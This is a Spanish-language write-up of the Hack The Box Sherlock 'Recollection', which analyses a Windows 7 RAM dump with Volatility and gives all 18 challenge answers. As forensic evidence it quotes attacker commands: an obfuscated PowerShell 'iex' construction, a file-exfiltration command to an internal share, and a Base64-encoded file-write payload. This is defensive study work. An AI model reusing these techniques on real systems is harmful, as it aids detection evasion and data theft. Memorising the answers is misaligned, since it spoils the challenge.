# Recollection: análisis forense de memoria RAM

🌎 [English](README.md) | **Español**

Writeup del Sherlock **Recollection** de Hack The Box (Blue Team / DFIR).

| | |
|---|---|
| **Plataforma** | Hack The Box, Sherlocks |
| **Dificultad** | Easy |
| **Categoría** | Forense de memoria |
| **Estado** | Retirado |
| **Resuelto** | 17/12/2026 (18 de 18 preguntas) |
| **Evidencia** | `recollection.bin` (volcado de RAM, 4,8 GB) |

> ⚠️ Este documento contiene todas las respuestas.

## Resumen del caso

Un integrante del equipo de seguridad hacía pruebas en un equipo con un sistema operativo viejo, del que se sospecha que fue comprometido. Solo se dispone de un volcado de su memoria RAM.

El análisis mostró que en el equipo `USER-PC` (Windows 7 SP1):

- Se usó PowerShell con comandos **ofuscados** y **codificados en Base64**.
- Se intentó copiar `Confidential.txt` a otro equipo de la red interna, **sin éxito**.
- Se intentó crear un archivo con el mensaje `hacked by mafia`, también **con error**.
- Se lanzó desde la consola un ejecutable malicioso ubicado en `Downloads`.
- Había un segundo ejecutable que **imitaba el nombre** de un proceso de Windows.

## Herramientas

| Herramienta | Uso |
|---|---|
| Volatility 2.6 | Análisis del volcado de memoria |
| `strings`, `grep` | Búsqueda de texto en el volcado |
| `base64` | Decodificación de comandos |
| VirusTotal | Consulta del malware por hash |

Elegí Volatility 2 porque el sistema es antiguo y sus plugins `clipboard` y `consoles` funcionan muy bien en Windows 7.

## Preparación de la evidencia

```bash
7z x recollection.zip
sha256sum recollection.bin
```

```
a3e2f3a39beee513246494604b529c0a318c981148c58eb4a2fb7591ade786f7  recollection.bin
```

El hash permite demostrar que la evidencia no se modificó durante el análisis.

![Extracción y hash](img/01-extraction-hash.png)

---

## Análisis

### 1 y 2. Sistema operativo y fecha del volcado

**Por qué:** Windows organiza la memoria de forma distinta según la versión. Sin el perfil correcto, Volatility no puede interpretar los datos.

```bash
vol2 -f recollection.bin imageinfo
```

![imageinfo](img/02-imageinfo.png)

- **Sistema operativo:** `Windows 7` (perfil `Win7SP1x64`)
- **Fecha del volcado:** `2022-12-19 16:07:30` UTC

La herramienta también sugiere Server 2008 R2, porque comparte prácticamente el mismo kernel. Windows 7 es coherente con el escenario.

### 3. Comando copiado al portapapeles

**Por qué:** el texto copiado queda en RAM hasta que se lo reemplaza.

```bash
vol2 -f recollection.bin --profile=Win7SP1x64 clipboard
```

![Portapapeles](img/03-clipboard.png)

**Respuesta:** `(gv '*MDR*').naMe[3,11,2]-joIN''`

### 4. Cmdlet oculto

| Parte | Qué hace |
|---|---|
| `gv '*MDR*'` | `Get-Variable`: encuentra la variable `MaximumDriveCount` |
| `.naMe[3,11,2]` | Toma las letras 3, 11 y 2 del nombre, contando desde cero: `i`, `e`, `x` |
| `-joIN''` | Las une: `iex` |

`iex` es el alias de **`Invoke-Expression`**, que ejecuta como código cualquier texto. Armarlo letra por letra evita que la palabra aparezca escrita y la detecte una regla simple. La consola recuperada en el punto siguiente muestra el resultado `iex`, lo que lo confirma.

### 5 y 6. Intento de exfiltración

**Por qué:** `consoles` recupera los comandos escritos **y la respuesta del equipo**, así que permite saber también si funcionaron.

```bash
vol2 -f recollection.bin --profile=Win7SP1x64 consoles | tee consoles.txt
grep -i -A 8 "confidential" consoles.txt
```

![Salida de consoles](img/04-consoles.png)

![Exfiltración y Base64](img/05-exfiltration-base64.png)

- **Comando:** `type C:\Users\Public\Secret\Confidential.txt > \\192.168.0.171\pulice\pass.txt`
- **¿Se exfiltró?** `No`. El equipo respondió `The network path was not found`.

El destino es una IP de la **misma red interna**, por lo que ese equipo también debería investigarse.

### 7. Archivo que se intentó crear

**Por qué:** `-e` es la abreviatura de `-EncodedCommand`, que recibe un comando en Base64. Base64 no es cifrado y se revierte directamente.

```bash
echo 'ZWNobyAiaGFja2VkIGJ5IG1hZmlhIiA+ICJDOlxVc2Vyc1xQdWJsaWNcT2ZmaWNlXHJlYWRtZS50eHQi' | base64 -d
```

```
echo "hacked by mafia" > "C:\Users\Public\Office\readme.txt"
```

**Respuesta:** `C:\Users\Public\Office\readme.txt`

El primer intento falló. PowerShell espera el texto en UTF-16 y este estaba codificado en texto simple, por eso la consola muestra un error con `????????`.

### 8. Nombre del equipo

**Por qué:** es un dato de configuración y se guarda en el hive `SYSTEM` del registro.

```bash
vol2 -f recollection.bin --profile=Win7SP1x64 printkey -K "ControlSet001\Control\ComputerName\ComputerName"
```

![Nombre del equipo](img/06-hostname.png)

**Respuesta:** `USER-PC`

### 9. Cuentas de usuario

**Por qué:** las cuentas locales se guardan en el hive `SAM`. `hashdump` muestra una por línea.

```bash
vol2 -f recollection.bin --profile=Win7SP1x64 hashdump
```

**Respuesta:** `3`. Los hashes se omiten a propósito.

### 10. Ubicación de `passwords.txt`

**Por qué:** `filescan` busca en memoria los objetos de archivos que el sistema abrió.

```bash
vol2 -f recollection.bin --profile=Win7SP1x64 filescan > filescan.txt
grep -i "passwords.txt" filescan.txt
```

![passwords.txt](img/07-passwords.png)

**Respuesta:** `\Device\HarddiskVolume2\Users\user\AppData\Local\Microsoft\Edge\User Data\ZxcvbnData\3.0.0.0\passwords.txt`

**Falso positivo:** por la carpeta `ZxcvbnData`, es el diccionario de claves comunes que usa Edge para medir la fortaleza de las contraseñas. No son credenciales robadas.

### 11. Ejecutable malicioso

El último comando de la consola ejecuta desde `Downloads` un archivo cuyo nombre es su propio hash.

```bash
grep -oP '[a-f0-9]{64}' consoles.txt | sort -u
```

![SHA-256](img/08-sha256.png)

**Respuesta:** `b0ad704122d9cffddd57ec92991a1e99fc1ac02d5b4d8fd31720978c02635cb1`

### 12 y 13. Imphash y fecha de creación

**Por qué:** con el hash se puede consultar VirusTotal **sin subir el archivo**. El imphash se calcula sobre las funciones que importa el programa y ayuda a encontrar variantes del mismo malware.

![VirusTotal](img/09-virustotal.png)

- **Imphash:** `d3b592cd9481e4f053b5362e22d61595`
- **Creación:** `2022-06-22 11:49:04` UTC

Es la fecha de compilación que declara el ejecutable, no la de llegada al equipo, y podría estar falsificada.

### 14. IP local

```bash
vol2 -f recollection.bin --profile=Win7SP1x64 netscan
```

![netscan](img/10-netscan.png)

**Respuesta:** `192.168.0.104`

### 15. Proceso padre de PowerShell

**Por qué:** PowerShell es legítimo. Lo que da contexto es **qué proceso lo abrió**.

```bash
vol2 -f recollection.bin --profile=Win7SP1x64 pstree | tee pstree.txt
grep -iE "explorer|cmd.exe|powershell" pstree.txt
```

![pstree](img/11-pstree.png)

```
explorer.exe (2032)
├── cmd.exe (4052)
│   └── powershell.exe (3532)   <- comandos maliciosos
└── powershell.exe (3688)
```

**Respuesta:** `cmd.exe`

### 16. Email utilizado

**Por qué:** lo que se escribe en un formulario web puede quedar como texto en la memoria del navegador.

```bash
strings recollection.bin | grep -oiE '[a-z0-9._%+-]+@(gmail|yahoo|hotmail|outlook)\.com' | sort | uniq -c | sort -nr
```

![Emails](img/12-emails.png)

**Respuesta:** `mafia_code1337@gmail.com`. El alias coincide con el mensaje `hacked by mafia`.

### 17. SIEM buscado

**Por qué:** las búsquedas quedan escritas en la URL, en el parámetro `q=`.

```bash
strings recollection.bin | grep -oiE '(bing|google)\.com/search\?[^ "]*' | grep -oiE '[?&]q=[^&]+' | sort | uniq -c | sort -nr | head -30
```

![Búsquedas](img/13-searches.png)

**Respuesta:** `Wazuh`, por la búsqueda `install wazuh agent windows`.

No todas las entradas fueron escritas por una persona: varias parecen sugerencias automáticas del buscador.

### 18. Ejecutable que imita a uno de Microsoft

```bash
grep -iE "Downloads.*\.exe" filescan.txt
```

![csrsss.exe](img/14-csrsss.png)

**Respuesta:** `csrsss.exe`, con una "s" de más. El legítimo es `csrss.exe` y se encuentra en `C:\Windows\System32`, no en `Downloads`.

---

## Línea de tiempo (UTC)

| Fecha y hora | Evento | Fuente |
|---|---|---|
| 2022-06-22 11:49:04 | Compilación del malware | VirusTotal |
| 2022-12-19 14:26:43 | Primera vez que se lo observó | VirusTotal |
| 2022-12-19 15:33:13 | Inicia `explorer.exe` | pstree |
| 2022-12-19 15:40:08 | Se abre `cmd.exe` | pstree |
| 2022-12-19 15:43:39 | Se abre PowerShell desde `explorer.exe` | pstree |
| 2022-12-19 15:44:44 | Se abre PowerShell desde `cmd.exe` | pstree |
| Entre 15:44:44 y 16:07:30 | Intento de exfiltración, comandos en Base64 y ejecución del malware | consoles |
| 2022-12-19 16:07:30 | Captura de la memoria | imageinfo |

## Indicadores de compromiso (IoCs)

| Tipo | Valor |
|---|---|
| SHA-256 | `b0ad704122d9cffddd57ec92991a1e99fc1ac02d5b4d8fd31720978c02635cb1` |
| SHA-1 | `d4702c8d69901b7a3bce553921d6f1488ee177d9` |
| MD5 | `a30321ef61b1ffedb24adeb49cc8ef9c` |
| Imphash | `d3b592cd9481e4f053b5362e22d61595` |
| Archivo | `csrsss.exe9541153d0e2cd21bdae11591f6be48407f896b75e1320628346b03.exe` |
| Archivo | `C:\Users\Public\Office\readme.txt` |
| IP interna de destino | `192.168.0.171` |
| Email | `mafia_code1337@gmail.com` |

## MITRE ATT&CK

| Técnica | ID | Evidencia |
|---|---|---|
| PowerShell | T1059.001 | Comandos en consola |
| Windows Command Shell | T1059.003 | `cmd.exe` como origen de PowerShell |
| Command Obfuscation | T1027.010 | Armado de `iex` y uso de Base64 |
| Match Legitimate Name or Location | T1036.005 | `csrsss.exe` |
| Data from Local System | T1005 | Lectura de `Confidential.txt` |
| Exfiltration Over Alternative Protocol | T1048 | Intento fallido por recurso compartido |

## Conclusiones

1. **La exfiltración comprobada falló.** Eso no descarta otros intentos que no hayan dejado rastro en memoria.
2. **Posible alcance interno.** El destino `192.168.0.171` debería revisarse.
3. **Origen probable del malware.** Las búsquedas de `malwarebazaar` y `7 zip`, sumadas a los archivos nombrados con su hash, sugieren que se descargó de un repositorio público de muestras. Es una **hipótesis**, no un hecho probado.

### Limitaciones

Solo se contó con la memoria RAM. Para confirmar cuándo llegaron los archivos y si hubo persistencia harían falta el disco, los registros de eventos y el tráfico de red.

### Recomendaciones

- Aislar `USER-PC` y analizar `192.168.0.171`.
- Buscar los IoCs en el resto de la red.
- Reemplazar Windows 7, que ya no tiene soporte.
- Habilitar el registro de PowerShell (Script Block Logging, evento 4104) donde el sistema lo permita.

## Qué aprendí

- Identificar el perfil de un volcado y analizarlo con Volatility.
- Reconocer y revertir ofuscación en PowerShell.
- Usar la relación entre procesos para dar contexto a una actividad.
- Distinguir un hallazgo real de un falso positivo, y un hecho de una hipótesis.

![Sherlock resuelto](img/15-solved.png)
